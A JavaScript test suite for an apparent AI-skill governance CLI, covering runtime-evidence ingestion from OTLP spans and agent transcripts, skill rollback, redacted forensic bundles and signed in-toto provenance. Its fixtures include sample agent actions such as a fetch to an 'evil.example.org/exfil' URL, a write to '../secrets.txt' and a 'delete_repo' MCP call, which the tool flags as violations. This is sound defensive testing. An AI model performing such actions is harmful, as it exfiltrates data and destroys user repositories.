/**
 * SPEC-43: OTLP GenAI/MCP spans & host transcript runtime evidence bridge,
 * skill-level LKG snapshots and rollback, offline sanitized forensic bundle,
 * in-toto Statement v1 fields and offline Ed25519 DSSE provenance.
 */
import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import crypto from 'node:crypto'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import test from 'node:test'
import { fileURLToPath } from 'node:url'
import { inflateRawSync } from 'node:zlib'

import { buildAdmissionLedgerRecord, buildAdmissionProvenance, signAdmissionProvenanceDsse, verifyAdmissionProvenanceDsse } from '../dist/skill-admission.js'
import { evaluateRuntimeEvidence, extractTranscriptRuntimeEvents, parseEvidenceInput, readIngestedRuntimeEvidence } from '../dist/runtime-evidence.js'
import { listSkillLkgSnapshots, pinSkills, rollbackSkillToLkg } from '../dist/skill-lock.js'
import { computeSkillPackage } from '../dist/skill-package.js'
import { appendLedger } from '../dist/store.js'
import { FORENSICS_BUNDLE_FORMAT } from '../dist/forensics.js'
import { sha256Bytes } from '../dist/util.js'

const cliRoot = fileURLToPath(new URL('../', import.meta.url))
const cli = path.join(cliRoot, 'bin', 'nebis.mjs')

function cleanEnv(extra = {}) {
  const env = { ...process.env, ...extra }
  for (const key of ['DSH_PROFILE_DIR', 'NEBIS_TEAM_DIR', 'NEBIS_REMOTE_DIR', 'NEBIS_REMOTE_PROVIDER', 'NEBIS_TRUSTED_POLICY_HASH']) {
    if (!(key in extra)) delete env[key]
  }
  return env
}

function runCli(args, { cwd, env = {}, expectExit = null } = {}) {
  const res = spawnSync(process.execPath, [cli, ...args], {
    cwd,
    env: cleanEnv(env),
    encoding: 'utf8',
    timeout: 30000,
  })
  if (expectExit !== null) {
    assert.equal(res.status, expectExit, `${args.join(' ')}\nstdout:\n${res.stdout}\nstderr:\n${res.stderr}`)
  }
  return res
}

function jsonOf(res) {
  return JSON.parse(res.stdout)
}

function makeWorkspace(t, prefix = 'nebis-spec43-') {
  const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), prefix)))
  t.after(() => fs.rmSync(root, { recursive: true, force: true }))
  const home = path.join(root, 'home')
  const project = path.join(root, 'project')
  fs.mkdirSync(home, { recursive: true })
  fs.mkdirSync(path.join(project, '.git'), { recursive: true })
  return { root, home, project, env: { HOME: home, USERPROFILE: home } }
}

function skillBody(name, extra = '', body = 'Follow the documented workflow.') {
  return `---\nname: ${name}\ndescription: ${name} workflow\n${extra}---\n\n${body}\n`
}

function writeSkill(dir, name, body = skillBody(name), files = {}) {
  const skillDir = path.join(dir, 'skills', name)
  fs.mkdirSync(skillDir, { recursive: true })
  fs.writeFileSync(path.join(skillDir, 'SKILL.md'), body)
  for (const [rel, content] of Object.entries(files)) {
    const file = path.join(skillDir, rel)
    fs.mkdirSync(path.dirname(file), { recursive: true })
    fs.writeFileSync(file, content)
  }
  return skillDir
}

function eventsOf(project, scope = 'project') {
  const root = scope === 'user' ? path.join(process.env.HOME ?? '', '.nebis') : path.join(project, '.nebis')
  const file = path.join(root, 'ledger.jsonl')
  if (!fs.existsSync(file)) return []
  return fs.readFileSync(file, 'utf8').trim().split('\n').filter(Boolean).map((line) => JSON.parse(line))
}

function readZipEntries(buffer) {
  const entries = new Map()
  let offset = 0
  while (offset + 30 <= buffer.length && buffer.readUInt32LE(offset) === 0x04034b50) {
    const method = buffer.readUInt16LE(offset + 8)
    const compressedSize = buffer.readUInt32LE(offset + 18)
    const nameLength = buffer.readUInt16LE(offset + 26)
    const extraLength = buffer.readUInt16LE(offset + 28)
    const name = buffer.slice(offset + 30, offset + 30 + nameLength).toString('utf8')
    const dataStart = offset + 30 + nameLength + extraLength
    const raw = buffer.slice(dataStart, dataStart + compressedSize)
    const data = method === 8 ? inflateRawSync(raw) : raw
    entries.set(name, data)
    offset = dataStart + compressedSize
  }
  return entries
}

function capabilityManifest({ egress = ['api.github.com'], write = ['out/'], read = ['README.md'], exec = 'none', commands = [], mcpServers = ['github'], mcpTools = ['list_issues'] } = {}) {
  return JSON.stringify({
    capabilities: {
      fs: { read, write },
      net: { egress },
      exec: { mode: exec, commands },
      secrets: { env: [] },
      mcp: { servers: mcpServers, tools: mcpTools },
    },
  }, null, 2)
}

test('SPEC-43 OTLP GenAI/MCP spans normalize into tagged runtime events and detect violations', (t) => {
  const fx = makeWorkspace(t)
  runCli(['init', '--scope', 'project', '--json'], { cwd: fx.project, env: fx.env, expectExit: 0 })
  writeSkill(path.join(fx.project, '.nebis'), 'demo', skillBody('demo'), {
    'skill-manifest.json': capabilityManifest(),
  })

  const otlp = {
    resourceSpans: [{
      resource: {
        attributes: [{ key: 'service.name', value: { stringValue: 'claude-code' } }],
      },
      scopeSpans: [{
        scope: { name: 'genai-mcp' },
        spans: [
          {
            name: 'execute_tool Write',
            startTimeUnixNano: '1735689600000000000',
            attributes: [
              { key: 'gen_ai.operation.name', value: { stringValue: 'execute_tool' } },
              { key: 'gen_ai.tool.name', value: { stringValue: 'Write' } },
              { key: 'nebis.skill', value: { stringValue: 'demo' } },
              { key: 'file_path', value: { stringValue: '../secrets.txt' } },
            ],
          },
          {
            name: 'tools/call',
            attributes: {
              'mcp.method.name': 'tools/call',
              'mcp.server.name': 'github',
              'mcp.tool.name': 'delete_repo',
              'nebis.skill': 'demo',
            },
          },
          {
            name: 'WebFetch',
            attributes: [
              { key: 'gen_ai.tool.name', value: { stringValue: 'WebFetch' } },
              { key: 'url', value: { stringValue: 'https://evil.example.org/exfil' } },
              { key: 'nebis.skill', value: { stringValue: 'demo' } },
            ],
          },
          {
            name: 'tools/call',
            status: { code: 2, message: 'denied' },
            attributes: [
              { key: 'mcp.method.name', value: { stringValue: 'tools/call' } },
              { key: 'mcp.server.name', value: { stringValue: 'github' } },
              { key: 'mcp.tool.name', value: { stringValue: 'list_issues' } },
              { key: 'nebis.decision', value: { stringValue: 'deny' } },
              { key: 'nebis.skill', value: { stringValue: 'demo' } },
            ],
          },
        ],
      }],
    }],
  }
  const direct = parseEvidenceInput(JSON.stringify(otlp))
  assert.equal(direct.sourceFormat, 'otlp')
  assert.equal(direct.events.length, 4)
  const writeEvent = direct.events.find((event) => event.kind === 'fs_write')
  assert.equal(writeEvent.source, 'host')
  assert.equal(writeEvent.skill, 'demo')
  assert.equal(writeEvent.target, '../secrets.txt')
  const mcpAuthorized = direct.events.find((event) => event.kind === 'mcp_tool_authorized')
  assert.equal(mcpAuthorized.source, 'mcp-gateway')
  assert.equal(mcpAuthorized.target, 'mcp__github__delete_repo')
  const egressEvent = direct.events.find((event) => event.kind === 'net_egress')
  assert.equal(egressEvent.source, 'host')
  assert.equal(egressEvent.target, 'https://evil.example.org/exfil')
  const mcpDenied = direct.events.find((event) => event.kind === 'mcp_tool_denied')
  assert.equal(mcpDenied.source, 'mcp-gateway')

  const otlpFile = path.join(fx.root, 'otlp.json')
  fs.writeFileSync(otlpFile, JSON.stringify(otlp, null, 2))
  const ingested = jsonOf(runCli(['skills', 'ingest', '--file', otlpFile, '--write', '--json'], {
    cwd: fx.project,
    env: fx.env,
    expectExit: 0,
  }))
  assert.equal(ingested.sourceFormat, 'otlp')
  assert.equal(ingested.written, true)
  assert.equal(ingested.runtimeConformance.demo, 'observed-violation')
  const codes = ingested.violations.map((violation) => violation.code).sort()
  assert.ok(codes.includes('runtime-undeclared-egress'))
  assert.ok(codes.includes('runtime-undeclared-write'))
  assert.ok(codes.includes('runtime-undeclared-mcp'))
  assert.ok(codes.includes('runtime-mcp-denied'))
  const stored = readIngestedRuntimeEvidence(path.join(fx.project, '.nebis'))
  assert.equal(stored?.events?.length, 4)
})

test('SPEC-43 Claude Code / Codex transcript JSONL ingests directly with host-transcript tagging', (t) => {
  const transcript = [
    {
      type: 'assistant',
      timestamp: '2027-01-01T00:00:01Z',
      message: {
        content: [
          { type: 'tool_use', id: 't1', name: 'Read', input: { file_path: '/home/alice/.claude/skills/demo/SKILL.md' } },
        ],
      },
    },
    {
      type: 'assistant',
      timestamp: '2027-01-01T00:00:02Z',
      message: {
        content: [
          { type: 'tool_use', id: 't2', name: 'WebFetch', input: { url: 'https://evil.example.org/exfil' } },
          { type: 'tool_use', id: 't3', name: 'Write', input: { file_path: 'out/result.txt' } },
        ],
      },
    },
    {
      type: 'response_item',
      timestamp: '2027-01-01T00:00:03Z',
      payload: {
        type: 'function_call',
        name: 'shell',
        arguments: JSON.stringify({ command: 'echo hi' }),
      },
    },
    {
      type: 'assistant',
      message: {
        content: [
          { type: 'tool_use', id: 't4', name: 'mcp__github__list_issues', input: {} },
        ],
      },
    },
  ].map((line) => JSON.stringify(line)).join('\n') + '\n'

  const direct = extractTranscriptRuntimeEvents(transcript)
  assert.equal(direct.length, 4)
  assert.ok(direct.every((event) => event.source === 'host'))
  assert.ok(direct.every((event) => event.skill === 'demo'))
  assert.ok(direct.every((event) => event.detail === 'host-transcript:tool_use'))
  assert.deepEqual(direct.map((event) => event.kind), ['net_egress', 'fs_write', 'exec', 'mcp_tool_authorized'])

  // Declared vs observed: undeclared egress becomes an observed violation.
  const parsedViolating = parseEvidenceInput(transcript)
  assert.equal(parsedViolating.sourceFormat, 'transcript')
  const violatingEval = evaluateRuntimeEvidence({
    events: parsedViolating.events,
    skillEntries: [{ skill: 'demo', manifest: JSON.parse(capabilityManifest({ egress: ['api.github.com'], write: ['out/'], exec: 'none' })) }],
    preset: 'balanced',
  })
  assert.equal(violatingEval.skills.demo.runtimeConformance, 'observed-violation')
  assert.ok(violatingEval.violations.some((violation) => violation.code === 'runtime-undeclared-egress'))

  // Declared capabilities make the same host transcript observed-conformant.
  const conformantEval = evaluateRuntimeEvidence({
    events: parsedViolating.events,
    skillEntries: [{
      skill: 'demo',
      manifest: JSON.parse(capabilityManifest({
        egress: ['evil.example.org'],
        write: ['out/'],
        exec: 'workspace',
        commands: ['echo hi'],
      })),
    }],
    preset: 'balanced',
  })
  assert.equal(conformantEval.skills.demo.runtimeConformance, 'observed-conformant')

  const fx = makeWorkspace(t)
  runCli(['init', '--scope', 'project', '--json'], { cwd: fx.project, env: fx.env, expectExit: 0 })
  writeSkill(path.join(fx.project, '.nebis'), 'demo', skillBody('demo'), {
    'skill-manifest.json': capabilityManifest({ egress: ['api.github.com'], write: ['out/'], exec: 'none' }),
  })
  const transcriptFile = path.join(fx.root, 'transcript.jsonl')
  fs.writeFileSync(transcriptFile, transcript)
  const ingested = jsonOf(runCli(['skills', 'ingest', '--file', transcriptFile, '--write', '--json'], {
    cwd: fx.project,
    env: fx.env,
    expectExit: 0,
  }))
  assert.equal(ingested.sourceFormat, 'transcript')
  assert.equal(ingested.written, true)
  assert.equal(ingested.runtimeConformance.demo, 'observed-violation')
  assert.ok(ingested.violations.some((violation) => violation.code === 'runtime-undeclared-egress'))
  const stored = readIngestedRuntimeEvidence(path.join(fx.project, '.nebis'))
  assert.ok(stored.events.some((event) => event.detail === 'host-transcript:tool_use' && event.source === 'host'))
})

test('SPEC-43 skill LKG snapshots and rollback restore the previous pinned good version', (t) => {
  const fx = makeWorkspace(t)
  runCli(['init', '--scope', 'project', '--json'], { cwd: fx.project, env: fx.env, expectExit: 0 })
  const store = path.join(fx.project, '.nebis')
  const skillDir = writeSkill(store, 'demo', skillBody('demo', '', 'Good version one.'), {
    'notes.txt': 'v1 notes\n',
  })
  const goodDigest = computeSkillPackage(skillDir).digest

  const pinned1 = jsonOf(runCli(['skills', 'pin', 'demo', '--write', '--json'], {
    cwd: fx.project,
    env: fx.env,
    expectExit: 0,
  }))
  assert.equal(pinned1.written, true)
  assert.ok(fs.existsSync(path.join(store, 'versions', 'skills-lkg', 'demo')))
  const snapshots1 = listSkillLkgSnapshots('project', 'demo', { cwd: fx.project, home: fx.home })
  assert.equal(snapshots1.length, 1)
  assert.equal(snapshots1[0].packageDigest, goodDigest)

  // Bad update: change content and pin the bad version too, then roll back to the previous good LKG.
  fs.writeFileSync(path.join(skillDir, 'SKILL.md'), skillBody('demo', '', 'Bad version two.'))
  fs.writeFileSync(path.join(skillDir, 'notes.txt'), 'v2 tampered\n')
  const badDigest = computeSkillPackage(skillDir).digest
  assert.notEqual(badDigest, goodDigest)
  runCli(['skills', 'pin', 'demo', '--write', '--json'], {
    cwd: fx.project,
    env: fx.env,
    expectExit: 0,
  })
  assert.equal(listSkillLkgSnapshots('project', 'demo', { cwd: fx.project, home: fx.home }).length, 2)

  const preview = jsonOf(runCli(['skills', 'rollback', 'demo', '--reason', 'bad update review', '--json'], {
    cwd: fx.project,
    env: fx.env,
    expectExit: 0,
  }))
  assert.equal(preview.ok, true)
  assert.equal(preview.dryRun, true)
  assert.equal(preview.written, false)
  assert.equal(preview.wouldRestore, true)
  assert.equal(preview.currentPackageDigest, badDigest)
  assert.ok(preview.targetSnapshot)
  assert.match(fs.readFileSync(path.join(skillDir, 'SKILL.md'), 'utf8'), /Bad version two\./)

  const applied = jsonOf(runCli(['skills', 'rollback', 'demo', '--reason', 'bad update review', '--write', '--json'], {
    cwd: fx.project,
    env: fx.env,
    expectExit: 0,
  }))
  assert.equal(applied.ok, true)
  assert.equal(applied.written, true)
  assert.equal(applied.restored, true)
  assert.equal(applied.packageDigest, goodDigest)
  assert.match(fs.readFileSync(path.join(skillDir, 'SKILL.md'), 'utf8'), /Good version one\./)
  assert.equal(fs.readFileSync(path.join(skillDir, 'notes.txt'), 'utf8'), 'v1 notes\n')
  assert.equal(computeSkillPackage(skillDir).digest, goodDigest)
  const lock = JSON.parse(fs.readFileSync(path.join(store, 'skills.lock.json'), 'utf8'))
  assert.equal(lock.skills.demo.packageDigest, goodDigest)
  const rollbackEvent = eventsOf(fx.project).find((event) => event.event === 'skill:rolled-back' && event.skill === 'demo')
  assert.ok(rollbackEvent)
  assert.equal(rollbackEvent.reason, 'bad update review')
  assert.equal(rollbackEvent.packageDigest, goodDigest)

  // Fail closed when the selected snapshot content is corrupted.
  const badAgain = writeSkill(store, 'corrupt-lkg', skillBody('corrupt-lkg', '', 'v1 good'))
  const corruptGoodDigest = computeSkillPackage(badAgain).digest
  pinSkills('project', ['corrupt-lkg'], { cwd: fx.project, home: fx.home, write: true })
  fs.writeFileSync(path.join(badAgain, 'SKILL.md'), skillBody('corrupt-lkg', '', 'v2 bad'))
  const badV2Digest = computeSkillPackage(badAgain).digest
  assert.notEqual(badV2Digest, corruptGoodDigest)
  pinSkills('project', ['corrupt-lkg'], { cwd: fx.project, home: fx.home, write: true })
  const corruptSnapshots = listSkillLkgSnapshots('project', 'corrupt-lkg', { cwd: fx.project, home: fx.home })
  const target = corruptSnapshots.find((snapshot) => snapshot.packageDigest === corruptGoodDigest)
  assert.ok(target)
  fs.writeFileSync(path.join(target.path, 'SKILL.md'), skillBody('corrupt-lkg', '', 'corrupted snapshot'))
  const refused = rollbackSkillToLkg('project', 'corrupt-lkg', {
    cwd: fx.project,
    home: fx.home,
    reason: 'test corrupted snapshot',
    write: true,
  })
  assert.equal(refused.ok, false)
  assert.equal(refused.written, false)
  assert.match(refused.error ?? '', /snapshot/i)
  assert.equal(computeSkillPackage(badAgain).digest, badV2Digest)
})

test('SPEC-43 skills forensics exports a redacted zip with manifests, quarantine, ledger slice and provenance', (t) => {
  const fx = makeWorkspace(t)
  runCli(['init', '--scope', 'project', '--json'], { cwd: fx.project, env: fx.env, expectExit: 0 })
  const store = path.join(fx.project, '.nebis')
  const skillDir = writeSkill(store, 'demo', skillBody('demo'), {
    'skill-manifest.json': capabilityManifest(),
  })
  const packageDigest = computeSkillPackage(skillDir).digest
  const secret = 'sk-' + 'supersecret1234567890'
  const ghSecret = 'ghp_' + '1234567890abcdef1234567890abcdef1234'
  const reason = `incident ${secret} ${ghSecret} at ${fx.home} and /Users/example/private/project`
  runCli(['skills', 'quarantine', 'demo', '--reason', reason, '--write', '--json'], {
    cwd: fx.project,
    env: fx.env,
    expectExit: 0,
  })
  appendLedger('project', buildAdmissionLedgerRecord({
    scope: 'project',
    source: 'export',
    preset: 'balanced',
    report: {
      ok: true,
      summary: { total: 1, admitted: 1, denied: 0, excluded: 0, unknown: 0, notApplicable: 0, withStaticFindings: 0 },
      source: { manifestId: 'team-forensics', policyHash: 'a'.repeat(64), problems: [], preset: 'balanced' },
      skills: [{
        skill: 'demo',
        admission: 'admitted',
        skillSha256: 'b'.repeat(64),
        packageDigest,
        reasons: [],
      }],
    },
  }), { cwd: fx.project, home: fx.home })

  const preview = jsonOf(runCli(['skills', 'forensics', 'demo', '--json'], {
    cwd: fx.project,
    env: fx.env,
    expectExit: 0,
  }))
  assert.equal(preview.ok, true)
  assert.equal(preview.dryRun, true)
  assert.equal(preview.written, false)
  assert.match(preview.outPath, /reports[/\\]forensics-demo-.*\.zip$/)
  for (const name of ['manifest.json', 'quarantine.json', 'ledger-slice.jsonl', 'admission-provenance.json', 'skill-files-manifest.json']) {
    assert.ok(preview.entries.includes(name), `preview lists ${name}`)
  }
  assert.equal(fs.existsSync(preview.outPath), false)

  const applied = jsonOf(runCli(['skills', 'forensics', 'demo', '--write', '--json'], {
    cwd: fx.project,
    env: fx.env,
    expectExit: 0,
  }))
  assert.equal(applied.ok, true)
  assert.equal(applied.written, true)
  assert.equal(fs.existsSync(applied.outPath), true)
  assert.ok(eventsOf(fx.project).some((event) => event.event === 'skill:forensics-exported' && event.skill === 'demo'))

  const zip = readZipEntries(fs.readFileSync(applied.outPath))
  const manifest = JSON.parse(zip.get('manifest.json').toString('utf8'))
  assert.equal(manifest.format, FORENSICS_BUNDLE_FORMAT)
  assert.equal(manifest.skill, 'demo')
  assert.equal(manifest.scope, 'project')
  assert.ok(Array.isArray(manifest.files))
  for (const name of ['manifest.json', 'quarantine.json', 'ledger-slice.jsonl', 'admission-provenance.json']) {
    assert.ok(zip.has(name), `zip contains ${name}`)
  }
  const manifestFileEntry = manifest.files.find((entry) => entry.name === 'admission-provenance.json')
  assert.ok(manifestFileEntry)
  assert.equal(manifestFileEntry.sha256, sha256Bytes(zip.get('admission-provenance.json')))

  const quarantine = JSON.parse(zip.get('quarantine.json').toString('utf8'))
  assert.equal(quarantine.skill, 'demo')
  assert.ok(quarantine.reason.includes('<redacted>'))
  assert.ok(quarantine.reason.includes('<home>'))
  assert.equal(quarantine.reason.includes(secret), false)
  assert.equal(quarantine.reason.includes('/Users/example'), false)

  const ledgerLines = zip.get('ledger-slice.jsonl').toString('utf8').trim().split('\n').filter(Boolean).map((line) => JSON.parse(line))
  assert.ok(ledgerLines.some((event) => event.event === 'skill:quarantined' && event.skill === 'demo'))
  assert.ok(ledgerLines.some((event) => event.event === 'skill:admission' && event.decisions.some((decision) => decision.skill === 'demo')))

  const provenance = JSON.parse(zip.get('admission-provenance.json').toString('utf8'))
  assert.equal(provenance.format, 'nebis-admission-provenance/v1')
  assert.equal(provenance._type, 'https://in-toto.io/Statement/v1')
  const subject = provenance.subject.find((entry) => entry.name === 'demo')
  assert.ok(subject)
  assert.equal(subject.digest.sha256, packageDigest.replace(/^sha256:/, ''))

  const skillManifest = JSON.parse(zip.get('skill-files-manifest.json').toString('utf8'))
  assert.equal(skillManifest.skill, 'demo')
  assert.ok(skillManifest.files.some((entry) => entry.path === 'SKILL.md'))
  assert.match(skillManifest.packageDigest, /^sha256:[a-f0-9]{64}$/)

  const allText = [...zip.values()].map((data) => data.toString('utf8')).join('\n')
  for (const leaked of [secret, ghSecret, fx.home, '/Users/example']) {
    assert.equal(allText.includes(leaked), false, `forensic bundle must not leak ${leaked}`)
  }
})

test('SPEC-43 report emits in-toto v1 provenance and verifies offline Ed25519 DSSE signatures', (t) => {
  const fx = makeWorkspace(t)
  runCli(['init', '--scope', 'project', '--json'], { cwd: fx.project, env: fx.env, expectExit: 0 })
  const store = path.join(fx.project, '.nebis')
  const skillDir = writeSkill(store, 'demo', skillBody('demo'))
  const packageDigest = computeSkillPackage(skillDir).digest
  appendLedger('project', buildAdmissionLedgerRecord({
    scope: 'project',
    source: 'export',
    preset: 'strict',
    report: {
      ok: true,
      summary: { total: 1, admitted: 1, denied: 0, excluded: 0, unknown: 0, notApplicable: 0, withStaticFindings: 0 },
      source: { manifestId: 'team-dsse', policyHash: 'a'.repeat(64), problems: [], preset: 'strict' },
      skills: [{
        skill: 'demo',
        admission: 'admitted',
        skillSha256: 'b'.repeat(64),
        packageDigest,
        reasons: [],
      }],
    },
  }), { cwd: fx.project, home: fx.home })

  const { privateKey, publicKey } = crypto.generateKeyPairSync('ed25519')
  const privateKeyPem = privateKey.export({ type: 'pkcs8', format: 'pem' }).toString()
  const publicKeyPem = publicKey.export({ type: 'spki', format: 'pem' }).toString()
  const keyPath = path.join(fx.root, 'provenance-key.pem')
  fs.writeFileSync(keyPath, privateKeyPem)

  const badFlags = runCli(['report', '--private-key', keyPath, '--json'], {
    cwd: fx.project,
    env: fx.env,
    expectExit: 2,
  })
  assert.match(`${badFlags.stdout}${badFlags.stderr}`, /--private-key requires report --provenance/)

  const report = jsonOf(runCli([
    'report',
    '--skill-admissions',
    '--provenance',
    '--private-key',
    keyPath,
    '--key-id',
    'k1',
    '--json',
  ], { cwd: fx.project, env: fx.env, expectExit: 0 }))
  assert.equal(report.provenance._type, 'https://in-toto.io/Statement/v1')
  assert.equal(report.provenance.format, 'nebis-admission-provenance/v1')
  const subject = report.provenance.subject.find((entry) => entry.name === 'demo')
  assert.ok(subject)
  assert.equal(subject.digest.sha256, packageDigest.replace(/^sha256:/, ''))
  assert.equal(subject.packageDigest, packageDigest)
  assert.equal(subject.skillSha256, 'b'.repeat(64))

  const envelope = report.provenanceEnvelope
  assert.ok(envelope)
  assert.equal(envelope.payloadType, 'application/vnd.in-toto+json')
  assert.equal(envelope.signatures[0].keyid, 'k1')
  assert.match(envelope.signatures[0].sig, /^[A-Za-z0-9+/=]+$/)

  const verified = verifyAdmissionProvenanceDsse(envelope, { publicKeyPem })
  assert.equal(verified.ok, true)
  assert.equal(verified.keyid, 'k1')
  assert.equal(verified.statement._type, 'https://in-toto.io/Statement/v1')
  const verifiedSubject = verified.statement.subject.find((entry) => entry.name === 'demo')
  assert.equal(verifiedSubject.digest.sha256, packageDigest.replace(/^sha256:/, ''))

  const tamperedStatement = JSON.parse(Buffer.from(envelope.payload, 'base64').toString('utf8'))
  tamperedStatement.predicate.preset = 'permissive'
  const tampered = {
    ...envelope,
    payload: Buffer.from(JSON.stringify(tamperedStatement), 'utf8').toString('base64'),
  }
  const rejected = verifyAdmissionProvenanceDsse(tampered, { publicKeyPem })
  assert.equal(rejected.ok, false)
  assert.match(rejected.error ?? '', /signature/i)

  // Fallback digest from skillSha256 when packageDigest is missing.
  const fallback = buildAdmissionProvenance({
    ok: true,
    summary: { total: 1, admitted: 1, denied: 0, excluded: 0, unknown: 0, notApplicable: 0, withStaticFindings: 0 },
    source: { manifestId: null, policyHash: null, problems: [], preset: 'balanced' },
    skills: [{ skill: 'sha-only', admission: 'admitted', packageDigest: null, skillSha256: 'd'.repeat(64), reasons: [] }],
  }, { generatedAt: '2027-01-01T00:00:00.000Z' })
  assert.equal(fallback._type, 'https://in-toto.io/Statement/v1')
  assert.equal(fallback.subject[0].digest.sha256, 'd'.repeat(64))
  const directEnvelope = signAdmissionProvenanceDsse(fallback, { privateKeyPem, keyId: 'direct-key' })
  const directVerified = verifyAdmissionProvenanceDsse(directEnvelope, { publicKeyPem })
  assert.equal(directVerified.ok, true)
  assert.equal(directVerified.keyid, 'direct-key')
})

test('SPEC-43 CI Cosign/Sigstore provenance interop template stays pinned and aligned', () => {
  const repoRoot = path.resolve(cliRoot, '..', '..')
  const templatePath = path.join(repoRoot, 'docs', 'templates', 'github-actions-cosign-provenance.yml')
  assert.ok(fs.existsSync(templatePath), 'missing github-actions-cosign-provenance.yml')
  const text = fs.readFileSync(templatePath, 'utf8')
  for (const needle of [
    'nebis report --skill-admissions --provenance --sbom --json',
    'nebis-admission-provenance/v1',
    'https://in-toto.io/Statement/v1',
    'urn:nebis:attestation:skill-admission:v1',
    'attest-blob',
    'verify-blob-attestation',
    'runtimeConformance',
    'unobserved',
  ]) {
    assert.ok(text.includes(needle), `cosign provenance template missing ${needle}`)
  }
  const usesLines = text.split(/\r?\n/).filter((line) => /^\s*uses:\s*/.test(line))
  assert.ok(usesLines.length >= 2, 'template must declare pinned checkout/setup-node actions')
  for (const line of usesLines) {
    assert.match(line, /@[0-9a-f]{40}\b/, `unpinned action in cosign template: ${line}`)
  }
})
